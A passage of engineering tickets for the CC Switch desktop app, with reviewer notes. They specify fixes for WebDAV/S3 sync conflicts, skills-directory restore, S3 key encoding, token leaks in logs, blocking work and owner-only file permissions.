- **Risks / compat**:
  - Editing an existing DB row whose spec is invalid (only possible via earlier unvalidated deep links) now fails with a
    validation error until the user fixes the spec.
  - Links without `enabled` behave as before.
  - No persisted format change.
- **Depends on**: none
- **Review notes**:
  - Skeptic 1 confirmed the validation and `enabled` gaps. Scope changes from cross-area overlap:
    - **Log redaction is removed from this ticket.** SHELL-02 owns the raw deep-link URL logs: the `lib.rs:143` DEBUG log,
      the `lib.rs:1614` macOS `RunEvent::Opened` INFO log (skeptic 1's missed finding, the most important leak), and
      moving `redact_url_for_log`.
    - The remaining `commands/deeplink.rs:11` INFO log sits in `parse_deeplink`, which the frontend never calls. The
      consolidator should add that one line to SHELL-02's scope.
    - FEUX-05 builds on this ticket's MCP preview and `enabled` semantics, and adds `maskSecret`/`isSensitiveKey`
      and the "already installed" notice. Keep `describeMcpServer` pure and exported, so FEUX-05 can extend it rather
      than duplicate it.
  - Other changes:
    - The id rules apply to deep-link input only, as skeptic 1 recommended, so existing rows stay editable.
    - The Rust tests moved to `src/deeplink/tests.rs`.
    - `~/.claude/` pre-creation is required in tests.
    - With logging removed, this is M at the lower end.
- **Verdict**: ACCEPT_WITH_CHANGES
- **Batch**: B11 `deeplink` (wave 1)

<a id="sync-08"></a>

### SYNC-08: Add a pull-before-push guard to auto-sync uploads (conflict detection, skip unchanged)
- **Type**: fix
- **Priority**: P1
- **Effort**: M
- **Files**: src-tauri/src/services/sync_protocol.rs, src-tauri/src/services/webdav_sync.rs, src-tauri/src/services/s3_sync.rs, src-tauri/src/services/webdav_auto_sync.rs, src-tauri/src/services/s3_auto_sync.rs, src-tauri/src/database/backup.rs
- **Problem**:
  - The auto workers upload the full snapshot 1-10 s after any change to a tracked table (`database/mod.rs:82-93` →
    `webdav_auto_sync.rs:105-131`, `s3_auto_sync.rs:~105-130`). They never look at the remote first.
  - If device B uploaded while device A was offline, A's next local edit silently overwrites B's snapshot: last writer
    wins, and B's changes are lost on every other device.
  - `upload` (`webdav_sync.rs:64-108`, `s3_sync.rs:49-91`) PUTs `db.sql`, `skills.zip` and `manifest.json` blindly:
    ```rust
    let snapshot = build_local_snapshot(db)?;
    let db_url = remote_file_url(settings, RemoteLayout::Current, REMOTE_DB_SQL)?;
    put_bytes(&db_url, &auth, snapshot.db_sql, "application/sql").await?;
    ```
  - `status.last_remote_manifest_hash` and `last_remote_etag` are written (`webdav_sync.rs:191-205`,
    `s3_sync.rs:168-185`) but never read.
  - Uploads are never skipped when nothing changed: `dump_sql` writes `-- 生成时间: {timestamp}` (`backup.rs:394-396`)
    into `db.sql`, so `snapshot_id` (a hash over the artifacts) changes on every export.
- **Proposed solution**:
  1. `dump_sql` gains an `include_timestamp: bool` parameter. `export_sql_string_for_sync` passes `false` and keeps the
     `-- CC Switch SQLite 导出` header (still accepted by `validate_cc_switch_sql_export`). The file and manual exports
     keep the timestamp.
  2. In `sync_protocol.rs`:
     ```rust
     pub(crate) enum UploadDecision { Proceed, SkipUnchanged { remote_hash: String }, RemoteChanged { device: String, created_at: String } }
     pub(crate) fn decide_upload(remote: Option<(&SyncManifest, &[u8])>, local_snapshot_id: &str, status: &WebDavSyncStatus) -> UploadDecision
     ```
     - no remote manifest → `Proceed`;
     - `remote.snapshot_id == local_snapshot_id` → `SkipUnchanged { remote_hash: sha256(remote bytes) }`;
     - `Some(sha256(remote bytes)) == status.last_remote_manifest_hash` → `Proceed`;
     - otherwise, including no recorded hash → `RemoteChanged`.

     S3 already reuses `WebDavSyncStatus`, so one function serves both transports.
  3. Add `pub async fn upload_auto(db, settings)` to `webdav_sync.rs` and `s3_sync.rs`:
     1. Build the snapshot.
     2. GET the Current-layout manifest with the existing helpers (`fetch_remote_snapshot(.., RemoteLayout::Current)`,
        or `s3::get_object(.., MAX_MANIFEST_BYTES)`). An unparseable manifest → `RemoteChanged`.
     3. Decide:
        - `Proceed` → the same PUT sequence as `upload`. Factor it into a private `put_snapshot`, which both functions
          call.
        - `SkipUnchanged` → no PUT. Persist success with `last_remote_manifest_hash = remote_hash` and the GET's etag,
          and return `{"status":"unchanged"}`.
        - `RemoteChanged` → no PUT. Return `AppError::localized("sync.remote_changed", zh, en)`, naming the remote
          device and `created_at`, and telling the user to download first or upload manually to overwrite.
  4. The auto workers call `upload_auto` instead of `upload`. The existing error path persists `last_error`
     (source `auto`) and emits `*-sync-status-updated` with `status: "error"`. Manual upload (`*_sync_upload` commands)
     is unchanged, because the UI shows the remote info before the user confirms.
  5. `upload_auto` must **not** take the sync lock itself. The worker already wraps it in `run_with_sync_lock`, and the
     tokio mutex is not re-entrant.
- **Acceptance criteria**:
  - Two consecutive `export_sql_string_for_sync()` calls on an unchanged DB return identical strings (same process,
    same DB). `export_sql_string()` still contains `生成时间`.
  - `decide_upload` unit tests cover all four branches, including "no recorded hash + differing remote" → `RemoteChanged`.
  - `SkipUnchanged` carries the remote manifest's hash, so the caller can persist it.
  - The auto workers no longer call `upload(` directly (grep), and `upload_auto` calls `decide_upload` before any
    `put_` call (code review).
- **Test plan**:
  - Unit tests in `sync_protocol.rs`:
    - `decide_upload_proceeds_without_remote`
    - `decide_upload_skips_when_snapshot_matches`
    - `decide_upload_proceeds_when_remote_hash_matches_status`
    - `decide_upload_blocks_on_unknown_remote`
  - In `backup.rs`: `sync_export_is_deterministic_for_unchanged_db` and `full_export_keeps_timestamp_header`. These are
    `#[serial]` only if they touch backups; `export_*` does not.
  - Run `cargo test --lib sync_protocol` and `cargo test --lib database::backup`.
- **Risks / compat**:
  - A device with auto-sync enabled but no recorded remote hash (never synced) against an existing remote is blocked
    until the user runs a manual download or upload. This is the safer default, and the error says so.
  - A TOCTOU window remains between the manifest GET and the PUTs. Document it in a code comment; conditional
    `If-Match` PUTs are out of scope.
  - Byte determinism is only promised for the same device and DB: `SELECT *` has no `ORDER BY`.
  - The protocol and manifest formats are unchanged. Older clients still import `db.sql` without the timestamp line.
- **Depends on**: SYNC-15
- **Review notes**:
  - Skeptic 1 confirmed everything (0.85). Amendments adopted:
    - (1) `SkipUnchanged` persists the remote hash and etag. Without this, the next real local change after another
      device uploaded identical content is falsely flagged.
    - (2) The TOCTOU window is documented.
    - (3) The "auto worker performs no PUT" test was dropped: there is no HTTP-mock dependency. The decision is pure and
      fully tested; the wiring is checked by grep and review.
    - (4) Same-device determinism only.
    - (5) Sequencing: this ticket depends on SYNC-15, which changes the same `upload`/`download` signatures to
      `Arc<Database>`. Land it after SYNC-10 as well if that is in flight (no lock re-entry).
  - Do not change the manual upload/download commands.
- **Verdict**: ACCEPT_WITH_CHANGES
- **Batch**: B14 `sync-transport` (wave 1)

<a id="sync-09"></a>

### SYNC-09: Sync restore must not wipe unmanaged skills; swap the skills dir by rename on the same filesystem
- **Type**: fix
- **Priority**: P1
- **Effort**: M
- **Files**: src-tauri/src/services/webdav_sync/archive.rs, src-tauri/src/services/sync_protocol.rs, src-tauri/src/services/skill.rs
- **Problem**:
  - `restore_skills_zip` (`webdav_sync/archive.rs:68-162`) replaces the **whole** SSOT with the archive contents:
    - it renames `ssot → ssot.bak`, after first deleting any stale `bak` unchecked (:145-150);
    - it then *copies* the extracted tree from the temp dir into place (:152) and deletes `bak` (:160).
  - With the Unified storage location, the SSOT is `~/.agents/skills` (`skill.rs:475-486`). That directory is shared
    with the external `skills` CLI (`.skill-lock.json`, :375-432), and `scan_unmanaged` (:1377-1436) treats foreign
    entries there as unmanaged. A sync download therefore deletes every skill installed by other tools that is not in
    the remote zip. It also deletes every hidden entry, because the zip skips dot-names (`archive.rs:224-226`).
  - Crash consistency: if the app dies mid-copy, a stale `skills.bak` remains, and the next restore deletes it without
    checking. `apply_snapshot` (`sync_protocol.rs:309-341`) also makes an extra full copy of the SSOT for rollback
    (`backup_current_skills`, `archive.rs:164-193`).
  ```rust
  if ssot.exists() {
      if bak.exists() { let _ = fs::remove_dir_all(&bak); }   // may destroy the only good copy
      fs::rename(&ssot, &bak).map_err(|e| AppError::io(&ssot, e))?;
  }
  if let Err(e) = copy_dir_recursive(&extracted, &ssot) { ... }
  ```
- **Proposed solution**:
  1. `pub(crate) fn restore_skills_zip_into(ssot: &Path, raw: &[u8], managed: &HashSet<String>) -> Result<SkillsSwap, AppError>`:
     1. `managed` holds the lower-cased `directory` values of `db.get_all_installed_skills()`, captured **before** the DB
        import.
     2. Extract (with the existing `enclosed_name` and entry/byte caps) into a sibling staging dir
        `<ssot_parent>/.<ssot_name>.incoming-<nonce>` on the same filesystem.
     3. For each top-level entry of the current SSOT, move it into staging (`fs::rename`) if both:
        - it is hidden (name starts with `.`) **or** its lower-cased name is not in `managed`; and
        - no top-level archive entry has the same name (case-insensitive).

        Record the moved names in `preserved`.
     4. If `ssot` exists, rename `ssot → <ssot_parent>/<ssot_name>.bak-<nonce>`. Then rename `staging → ssot`.
     5. On any error before the final rename, move the preserved entries back, remove staging, and return `Err`.
  2. `SkillsSwap { ssot, bak: Option<PathBuf>, preserved: Vec<String> }`:
     - `commit()` removes `bak`.
     - `rollback()`:
       1. move every `preserved` entry from `ssot` back into `bak`;
       2. rename `ssot → <ssot_name>.failed-<nonce>`;
       3. rename `bak → ssot` (if `bak` is `None`, leave `ssot` absent);
       4. remove the failed dir.
  3. `apply_snapshot`:
     1. resolve `ssot` via `SkillService::get_ssot_dir()`;
     2. capture `managed`;
     3. `swap = restore_skills_zip_into(...)?`;
     4. `db.import_sql_string_for_sync(sql)`: on `Ok`, `swap.commit()`; on `Err`, `swap.rollback()`. If both fail, use
        the existing combined error.
     5. Delete `backup_current_skills`/`restore_skills_from_backup` if they become unused, and the old `restore_skills_zip`.
  4. Crash recovery, in `SkillService::get_ssot_dir()` before `create_dir_all` (:483):
     - If the dir is missing **or empty**, and exactly one sibling `<name>.bak-*` exists, remove the empty dir and rename
       the backup back, with `log::warn!`.
     - The legacy `<name>.bak` (current code's name) is also recovered under the same condition.
     - Never delete a stale `.bak*` automatically.

     It has to live in `get_ssot_dir`: that function `create_dir_all`s the SSOT, so after a crash any later call
     (including the auto-upload's zip) would otherwise see an empty SSOT and upload an empty `skills.zip`.
- **Acceptance criteria**:
  - With managed set `{a}`, a local SSOT containing `a/`, `foreign/`, `.hidden/` and `.skill-meta`, and an archive
    containing `b/`, the result is `b/`, `foreign/`, `.hidden/` and `.skill-meta`. `a/` is removed (managed and absent
    from the archive).
  - An archive entry with the same name as an unmanaged local dir replaces it (archive wins).
  - If the DB import fails, the SSOT is byte-identical to before, including `foreign/` and `.hidden/`, and no
    `.incoming-*`, `.bak-*` or `.failed-*` siblings remain.
  - SSOT missing or empty plus exactly one `skills.bak-123` sibling → `get_ssot_dir()` returns the recovered content.
    With two `.bak-*` siblings, nothing is renamed and a warning is logged.
  - Managed-name comparison is case-insensitive (`Foo` in DB matches `foo/` on disk).
- **Test plan**:
  - Unit tests in `webdav_sync/archive.rs` on tempdirs (pass `ssot` explicitly; build the zips in memory):
    - `restore_preserves_unmanaged_and_hidden_entries`
    - `restore_removes_managed_skills_absent_from_archive`
    - `restore_archive_wins_over_unmanaged_same_name`
    - `rollback_restores_previous_tree_including_preserved_entries`
    - `commit_removes_backup`
  - In `services/skill.rs` (`#[serial]` + `CC_SWITCH_TEST_HOME`):
    - `get_ssot_dir_recovers_single_backup_when_empty`
    - `get_ssot_dir_ignores_ambiguous_backups`
  - Run `cargo test --lib webdav_sync::archive` and `cargo test --lib services::skill`.
- **Risks / compat**:
  - Behaviour only changes for unmanaged and hidden content, which is now preserved.
  - The archive format is unchanged.
  - If the user made the SSOT itself a symlink, the rename swap replaces it with a real dir. The current code does the
    same; document this in a comment.
  - The rename swap needs the staging dir on the same filesystem, which is guaranteed because it is a sibling.
- **Depends on**: none
- **Review notes**:
  - Skeptic 1 confirmed the problem and found two design flaws:
    - (1) `get_ssot_dir()` always `create_dir_all`s, so a "SSOT is missing" recovery condition can never fire. Changed
      to "missing **or empty**", and recovery moved into `get_ssot_dir` itself, so that no caller (the auto-upload
      included) can observe or upload the empty dir.
    - (2) Rollback must move the preserved entries back into `bak` before swapping, or they are lost. Now specified and
      tested.
  - Also added: case-insensitive matching, and the "archive wins" rule.
  - Same-file coordination: SYNC-14 edits the zip half of `archive.rs`. Land them one after the other.
  - SYNC-10's shared lock keeps a concurrent S3 upload from observing the swap window.
- **Verdict**: ACCEPT_WITH_CHANGES
- **Batch**: B15 `skills` (wave 1)

<a id="sync-10"></a>

### SYNC-10: Share one sync lock between WebDAV and S3 operations
- **Type**: fix
- **Priority**: P2
- **Effort**: S
- **Files**: src-tauri/src/services/sync_protocol.rs, src-tauri/src/services/webdav_sync.rs, src-tauri/src/services/s3_sync.rs, src-tauri/src/commands/webdav_sync.rs, src-tauri/src/commands/s3_sync.rs
- **Problem**:
  - Each transport has its own `OnceLock<tokio::sync::Mutex<()>>` (`services/webdav_sync.rs:32-43`,
    `services/s3_sync.rs:26-37`). A WebDAV download and an S3 upload, manual or auto, can therefore run concurrently.
  - During the download's skills restore, `archive.rs:145-152` renames the SSOT away and copies the new tree in. An S3
    `upload` running in that window calls `zip_skills_ssot` → `SkillService::get_ssot_dir()`, which re-creates the
    SSOT **empty** (`skill.rs:483`). The S3 upload then publishes an empty or partial `skills.zip` with a
    self-consistent manifest. Other devices that download it lose their skills.
  - The window is narrow: the download's DB import uses the Backup API, which does not fire `update_hook`. It needs an
    independent tracked-table change within the debounce window, or overlapping manual operations.
- **Proposed solution**:
  1. Move `sync_mutex()` and `run_with_sync_lock()` into `sync_protocol.rs`. Keep `pub use` re-exports, or thin wrappers,
     under the old paths in `webdav_sync.rs` and `s3_sync.rs`, so both names resolve to the **same** static.
  2. Update the existing tests (`commands/webdav_sync.rs:185-226`, `commands/s3_sync.rs:177-217`,
     `services/s3_sync.rs:~293`) to use the shared mutex.
  3. Only the outermost entry points take the lock: the commands and the two auto-sync workers. Add a doc comment
     saying that service functions (`upload`, `download`, SYNC-08's `upload_auto`) must never take it, because the
     tokio mutex is not re-entrant.
  4. Leave the per-transport auto-sync suppression guards as they are. With a shared lock, an S3 auto-upload queued
     during a WebDAV download waits for the lock and then zips the fully restored SSOT. Today's behaviour, where S3
     mirrors a WebDAV download, is kept.
- **Acceptance criteria**:
  - `std::ptr::eq(webdav_sync::sync_mutex(), s3_sync::sync_mutex())`.
  - While a test holds the WebDAV lock, an S3 `run_with_sync_lock` future does not complete; it completes after the
    guard is dropped.
  - Existing sync tests pass.
- **Test plan**:
  - `#[tokio::test] #[serial] shared_lock_serializes_webdav_and_s3_operations` and `sync_mutex_is_shared_across_transports`
    in `sync_protocol.rs`. Use the same pattern as the existing `webdav_sync_mutex_serializes_concurrent_access`.
  - Run `cargo test --lib sync_`, `cargo test --lib webdav`, `cargo test --lib s3` and `cargo clippy -- -D warnings`.
- **Risks / compat**:
  - Operations across transports are now serialized, which is slightly slower when both are enabled.
  - No event, payload or frontend changes.
  - Known gap (deferred): `SkillService` install, update and uninstall mutate the SSOT without any sync lock. A
    concurrent upload can still zip a skill that is mid-copy.
- **Depends on**: none
- **Review notes**:
  - Skeptic 2 confirmed the duplication and the race, with corrections:
    - the SSOT is re-created **empty**, not left absent;
    - the window is narrow;
    - unifying suppression would stop S3 from mirroring a WebDAV download (a behaviour change);
    - merging the workers, command helpers and services needs a trait over the two settings types (about 10 files,
      upper-M).
  - Per skeptic 2's split suggestion, this ticket keeps only the **S correctness core** (the shared lock). It is enough
    on its own, because the S3 worker waits for the download to finish.
  - **Deferred** to a follow-up refactor after SYNC-08 and SYNC-15 land:
    - deduplicating `webdav_auto_sync.rs`/`s3_auto_sync.rs` (about 270 near-identical lines);
    - the duplicated command helpers (`persist_sync_error`, `require_enabled_*`, `map_sync_result`);
    - the upload/download bodies.
  - Type changed from refactor to fix.
- **Verdict**: ACCEPT_WITH_CHANGES
- **Batch**: B14 `sync-transport` (wave 1)

<a id="sync-11"></a>

### SYNC-11: Encode S3 object keys per SigV4, reject dot segments, and stop panicking on bad header bytes
- **Type**: fix
- **Priority**: P2
- **Effort**: S
- **Files**: src-tauri/src/services/s3.rs, src-tauri/src/services/s3_sync.rs, src-tauri/src/settings.rs
- **Problem**:
  - `s3_key` (`s3_sync.rs:223-228`) formats the raw `remote_root` and `profile`. `build_object_url` (`s3.rs:64-74`)
    pastes the key unencoded, and `sign_request` takes the canonical URI from `url.path()` (`s3.rs:150-152`). The
    existing `uri_encode` (`s3.rs:107-122`) is only used for query strings.
  - The `url` crate's path encode set leaves `+ ! $ & ' ( ) * , ; = : @ [ ] |` literal. SigV4 for S3 requires every byte
    except `A-Za-z0-9-_.~` (and `/`) to be percent-encoded. Profiles containing those characters get 403
    SignatureDoesNotMatch.
  - A `#` or `?` in the profile or root ends the URL path, so `db.sql`, `skills.zip` and `manifest.json` are all PUT to
    the same object. Download then fails hash verification.
  - `..` segments are resolved by URL parsing, so on path-style (custom) endpoints `remote_root = "../other"` targets
    another bucket.
  - `sign_request` calls `.parse().unwrap()` on header values (`s3.rs:145-147, 226`). A control character in
    `access_key_id` panics inside the auto-sync task. That task is never respawned, because `DB_CHANGE_TX` stays set,
    so auto-sync stops until restart. This is reachable only through a hand-edited `settings.json`, because
    `normalize()` trims and the inputs are single-line.
- **Proposed solution**:
  1. `fn encode_key(key: &str) -> String`: split on `/`, run `uri_encode(seg, true)` on each segment, then re-join with
     `/`. Use it in `build_object_url` for the key part only.
  2. Extract a pure `fn canonical_request(method, url: &Url, headers, body_hash) -> (String, String /*signed headers*/)`
     from `sign_request` so it can be tested.
  3. Make `sign_request` return `Result<(), AppError>`. Map `InvalidHeaderValue` to
     `AppError::localized("s3.invalid_header_value", …)` naming the field, but not its value. Propagate at the callers.
  4. In `S3SyncSettings::validate`, reject:
     - control characters (`char::is_control`) in `bucket`, `region`, `access_key_id`, `endpoint`, `remote_root` and
       `profile`;
     - any `.` or `..` segment in `remote_root` or `profile`.

     Do **not** reject empty segments (`a//b`): S3 accepts them and existing configs work. Do not add WebDAV checks.
- **Acceptance criteria**:
  - With `profile = "a+b#c"`, `build_object_url(&creds, &s3_key(&settings, "manifest.json"))` ends with
    `/a%2Bb%23c/manifest.json`.
  - With `profile = "工作 1"`, the URL is identical before and after the change: `%E5%B7%A5%E4%BD%9C%201`, uppercase hex.
  - The canonical request built for key `test$file.text` has the canonical URI `/test%24file.text`. This is the
    AWS-documented S3 "PUT Object" example; if the implementer reproduces the doc's exact headers, also pin its
    published signature.
  - `rg '\.parse\(\)\.unwrap\(\)' src-tauri/src/services/s3.rs` finds nothing outside `#[cfg(test)]`.
  - `validate()` rejects `profile = ".."`, `remote_root = "x/../y"` and `access_key_id = "AK\u{1}"`. It accepts
    `remote_root = "a//b"`.
- **Test plan**:
  - In `s3.rs` tests:
    - `object_url_encodes_reserved_chars_in_key`
    - `object_url_unchanged_for_non_ascii_and_space`
    - `canonical_request_uses_sigv4_encoded_path` (`test$file.text`)
    - `sign_request_returns_err_on_control_chars`
  - In `settings.rs`: `s3_validate_rejects_dot_segments_and_control_chars` and `s3_validate_allows_empty_segments`.
  - Run `cargo test --lib s3` and `cargo test --lib settings`.
- **Risks / compat**:
  - Profiles or roots containing `#`, `?`, `+`, `%` or other reserved characters map to a different (now correct) key.
    Those users see an empty remote once and must upload again; mention this in the changelog.
  - Alphanumeric, space and non-ASCII keys are unchanged.
  - Configs containing `.`/`..` segments now fail validation with a clear error.
- **Depends on**: none
- **Review notes**:
  - Skeptic 2 confirmed the encoding and panic claims against url 2.5.8 and `HeaderValue` rules. Corrections adopted:
    - The panic needs a hand-edited `settings.json` (hardening, cheap).
    - Dot segments are worse than stated: they can retarget another bucket. They are now explicitly rejected, because
      per-segment `uri_encode` leaves `.` unescaped.
    - WebDAV mirroring was dropped: `path_segments_mut` already encodes, and skips `.`/`..`.
    - Empty-segment rejection was dropped: `validate()` runs on every upload and download and would break working
      configs.
    - The botocore vector was replaced by the AWS-documented `test$file.text` example plus a canonical-request test.
    - The `build_object_url(profile)` acceptance item was mis-specified, because that function takes a key. Fixed.
  - CONFIG-02 also edits `settings.rs`, but different functions.
- **Verdict**: ACCEPT_WITH_CHANGES
- **Batch**: B14 `sync-transport` (wave 1)

<a id="sync-12"></a>

### SYNC-12: Fix Codex MCP HTTP mapping (duplicate `headers`, url-only import) and stop logging field values
- **Type**: fix
- **Priority**: P1
- **Effort**: S
- **Files**: src-tauri/src/mcp/codex.rs, src-tauri/src/mcp/grokbuild.rs (tests only), src-tauri/tests/mcp_commands.rs
- **Problem**:
  - Export (`json_server_to_toml_table`, `mcp/codex.rs:560-678`):
    - For `http`/`sse`, `core_fields = ["type","url","http_headers"]` (:569-572) omits `headers`. The typed branch writes
      `http_headers` (:640-653).
    - The generic loop (:657-674) then writes the same map **again** as an unknown `headers` inline table, and logs it
      with `log::info!("已转换自定义字段 '{key}' = {value:?}")`.
    - The default log level is `info` with a file target (`proxy/types.rs:354-360`, `lib.rs:353-361`). Bearer tokens
      in MCP `headers` therefore reach `~/.cc-switch/logs/cc-switch.log` on every Codex MCP projection, which includes
      every provider switch.
    - The extended-field branch logs values at debug.
  - Import (:66-215):
    - A missing `type` defaults to `stdio` (:74-78). Codex-native HTTP entries (`url` plus `http_headers`, no `type`)
      then fail `validate_server_spec` ("缺少 command") and are skipped with only a warning.
    - The import `core_fields` has the same gap: when both `http_headers` and a legacy `headers` table are present, the
      typed branch stores `http_headers` (:126-140) and the generic pass then overwrites `spec.headers` with the legacy
      table.
    - Values are logged at debug (:207).
  - `json_server_to_toml_table` is shared with Grok Build (`mcp/grokbuild.rs:26-35`). Grok removes `http_headers` and
    re-inserts it as `headers`, so Grok output is correct before and after the fix.
- **Proposed solution**:
  1. Add `"headers"` to the http/sse `core_fields` in both `json_server_to_toml_table` and the import helper.
  2. On import, infer the type when `type` is missing: `url` present and `command` absent → `"http"`; otherwise
     `"stdio"`. Codex supports stdio and streamable HTTP only, and Grok already infers this way (`grokbuild.rs:64-71`).
  3. Every log line in `mcp/codex.rs` that interpolates a field value (`{value:?}`, `{toml_val:?}`) logs only the field
     **name**. Demote the "custom field" log to `debug`.
- **Acceptance criteria**:
  - Exporting `{"type":"http","url":"u","headers":{"Authorization":"Bearer x"}}` yields a table with `http_headers` and
    no `headers` key.
  - Importing `[mcp_servers.f]\nurl="https://x"\nhttp_headers={A="b"}` yields
    `{"type":"http","url":"https://x","headers":{"A":"b"}}` and is not skipped.
  - When a table has both `http_headers={A="new"}` and `headers={A="old"}`, the import keeps `A = "new"`.
  - `rg 'value:\?\}|toml_val:\?\}' src-tauri/src/mcp/codex.rs` returns nothing.
  - The Grok Build tests (`converts_http_headers_to_unified_headers`,
    `writes_grokbuild_remote_server_without_codex_only_fields`) still pass.
- **Test plan**:
  - Add the first `#[cfg(test)] mod tests` to `mcp/codex.rs`:
    - `http_export_does_not_duplicate_headers`
    - `import_infers_http_for_url_only_entries`
    - `import_prefers_http_headers_over_legacy_headers`
  - Extend `tests/mcp_commands.rs` with `import_mcp_from_codex_url_only_server_is_imported`.
  - Run `cargo test --lib mcp::codex`, `cargo test --lib mcp::grokbuild` and `cargo test --test mcp_commands`.
- **Risks / compat**:
  - Existing Codex configs that contain a stray `headers` table keep it until CC Switch next rewrites that server's
    table, which happens on the next projection.
  - Url-only entries that were previously skipped now import as `http`, which is the intended behaviour.
- **Depends on**: none
- **Review notes**:
  - Skeptic 2 confirmed everything (0.9) and added the import-side overwrite bug and the Grok Build caller. Both are
    now in scope (tests only for Grok).
  - Priority raised from P2 to **P1**, because bearer tokens are written to the log file at INFO by default on every
    projection.
  - PROXYCORE-04 covers proxy log redaction, not this file, so there is no overlap.
- **Verdict**: ACCEPT_WITH_CHANGES
- **Batch**: B07 `config-misc` (wave 1)

<a id="sync-15"></a>

### SYNC-15: Run snapshot build/apply on the blocking pool instead of async workers
- **Type**: perf
- **Priority**: P2
- **Effort**: S
- **Files**: src-tauri/src/services/webdav_sync.rs, src-tauri/src/services/s3_sync.rs, src-tauri/src/services/webdav_auto_sync.rs, src-tauri/src/services/s3_auto_sync.rs, src-tauri/src/commands/webdav_sync.rs, src-tauri/src/commands/s3_sync.rs
- **Problem**:
  - `upload` and `download` are `async fn`s on the shared Tauri tokio runtime, which also hosts the local proxy
    (`proxy/server.rs:141`).
  - `upload` calls `build_local_snapshot(db)?` inline (`webdav_sync.rs:73`, `s3_sync.rs:55`). That function
    (`sync_protocol.rs:105-161`) does:
    - an in-memory copy of the whole DB under the `std::sync::Mutex` (`snapshot_to_memory`);
    - `dump_sql`;
    - zipping the SSOT and reading the zip into memory.
  - `download` calls `apply_snapshot(...)` inline (`webdav_sync.rs:147`, `s3_sync.rs:122`), which:
    - unzips up to 512 MiB;
    - backs up skills;
    - runs `execute_batch`;
    - runs the Backup API.
  - This blocks a runtime worker for up to seconds. The runtime is multi-threaded, so the impact is moderate, but it can
    delay proxied requests and IPC on machines with few cores.
- **Proposed solution**:
  1. Change `upload`/`download` (and SYNC-08's `upload_auto` if it has landed) to take `db: Arc<Database>`.
     - Commands already hold `state.db.clone()`.
     - Auto workers pass `Arc::clone(&db)`.
  2. Add `pub(crate) async fn run_blocking<T: Send + 'static>(f: impl FnOnce() -> Result<T, AppError> + Send + 'static) -> Result<T, AppError>`
     in `sync_protocol.rs`. It wraps `tauri::async_runtime::spawn_blocking` and maps `JoinError` to
     `AppError::localized("sync.blocking_task_failed", …)`.
  3. Wrap `build_local_snapshot` and `apply_snapshot` in it. Move owned `Vec<u8>`s and the `Arc` into the closure.
- **Acceptance criteria**:
  - Outside `#[cfg(test)]`, `rg -n 'build_local_snapshot\(|apply_snapshot\(' src-tauri/src/services/{webdav_sync,s3_sync}.rs`
    shows only calls inside `run_blocking` closures.
  - Existing sync tests pass, and `cargo clippy -- -D warnings` is clean.
- **Test plan**:
  - `#[tokio::test(flavor = "multi_thread")] run_blocking_executes_on_a_different_thread`: compare
    `std::thread::current().id()` inside and outside the closure (helper test only).
  - `run_blocking_maps_panics_to_error`.
  - Run `cargo test --lib sync_protocol`, `cargo test --lib webdav`, `cargo test --lib s3` and
    `cargo clippy -- -D warnings`.
- **Risks / compat**:
  - No functional change.
  - `spawn_blocking` does **not** shorten the DB mutex hold during `snapshot_to_memory`; the proxy's request logging still
    contends on it.
  - Cancellation: if the awaiting future is dropped, the blocking work keeps running after the sync-lock guard is
    released. Commands and workers are not cancelled today; note this in a comment.
- **Depends on**: none
- **Review notes**:
  - Skeptic 2 confirmed the problem with corrections:
    - The impact is moderate, not severe.
    - The DB mutex hold time is unchanged.
    - The proposed thread-name test is invalid: in tokio 1.50 the blocking-pool threads have the same name as the
      workers (`tokio-rt-worker`), and `#[tokio::test]` runs on the libtest thread. It was replaced by a thread-id test
      on the helper, plus the grep criterion.
  - This lands before SYNC-08, which builds on the `Arc<Database>` signatures.
- **Verdict**: ACCEPT_WITH_CHANGES
- **Batch**: B14 `sync-transport` (wave 1)

<a id="sync-18"></a>

### SYNC-18: Restrict permissions on the app data dir, live DB, DB backups, SQL exports and env backups (unix)
- **Type**: security
- **Priority**: P2
- **Effort**: S
- **Files**: src-tauri/src/database/mod.rs, src-tauri/src/database/backup.rs, src-tauri/src/services/env_manager.rs
- **Problem**:
  - The live DB `cc-switch.db` (`database/mod.rs:100-108`, `Connection::open`) and every DB backup
    (`backup.rs:320-329`, `Connection::open` in a `create_dir_all`'d `backups/`) hold all provider API keys in
    plaintext. They are created under the default umask, usually 0644, inside a 0755 `~/.cc-switch`.
  - SQL exports go through `atomic_write`, which copies the mode only from an existing target (`config.rs:322-329`).
  - Env-var backups (`env_manager.rs:59-63`, plain `fs::write`) store the removed keys' values.
  - `settings.json` and the OAuth token files are already 0600 (`settings.rs:683-688`,
    `copilot_auth.rs:1273-1279`).
  - On macOS, home directories are world-traversable by default (0755), so other local users can read these files.
    Many Linux distros use 0700/0750 homes, which limits exposure there.
  - CONFIG-10 hardens the live CLI config files and explicitly leaves the DB and DB backups to this ticket.
- **Proposed solution** (`#[cfg(unix)]`, no-ops elsewhere; add small helpers
  `fn set_mode(path, mode) -> Result<(), AppError>` in `database/mod.rs` or `config.rs`):
  1. `Database::init`, after `create_dir_all`:
     - if the app config dir is the **default** location (`crate::app_store::get_app_config_dir_override().is_none()`),
       set it to 0700;
     - always set `cc-switch.db` to 0600, after `Connection::open`, both for new and existing files.

     SQLite creates `-journal`/`-wal` files with the DB file's mode.
  2. `backup_database_file` (as reshaped by DATA-01):
     - after `create_dir_all(backups)`, set `backups/` to 0700;
     - before `Connection::open(&backup_path)`, pre-create the file with
       `OpenOptions::new().write(true).create_new(true).mode(0o600)`. SQLite accepts the 0-byte file as an empty
       database.
  3. `export_sql`: write with CONFIG-07's `atomic_write_with_options(path, data, AtomicWriteOptions { mode: FileMode::Force(0o600), durable: true })`.
     The mode is set on the temp file before the rename, so there is no 0644 window.
  4. Env backups (after SYNC-06 moves them under `get_app_config_dir()/backups`): create them with
     `OpenOptions::create_new(true).mode(0o600)`.
- **Acceptance criteria** (unix):
  - After `Database::init` in a fresh test home: `cc-switch.db` is `0o600` and the default app config dir is `0o700`.
    An existing 0644 DB becomes 0600.
  - With an app-config-dir override, the override directory's mode is left unchanged.
  - A new DB backup file is `0o600` and `backups/` is `0o700`.
  - The SQL export target is `0o600`, both new and overwriting an existing 0644 file.
  - A new env backup is `0o600`.
  - Windows builds compile unchanged (`#[cfg(unix)]`).
- **Test plan**:
  - `#[cfg(unix)] #[serial]` tests with `CC_SWITCH_TEST_HOME` set to a fresh tempdir. Modes are asserted with
    `metadata().permissions().mode() & 0o777`; this works as root too.
    - `database/backup.rs`: `backup_file_and_dir_are_owner_only`, `export_sql_is_owner_only_even_when_overwriting`.
    - `database/mod.rs` tests or `database/tests.rs`: `init_restricts_db_and_default_dir`.
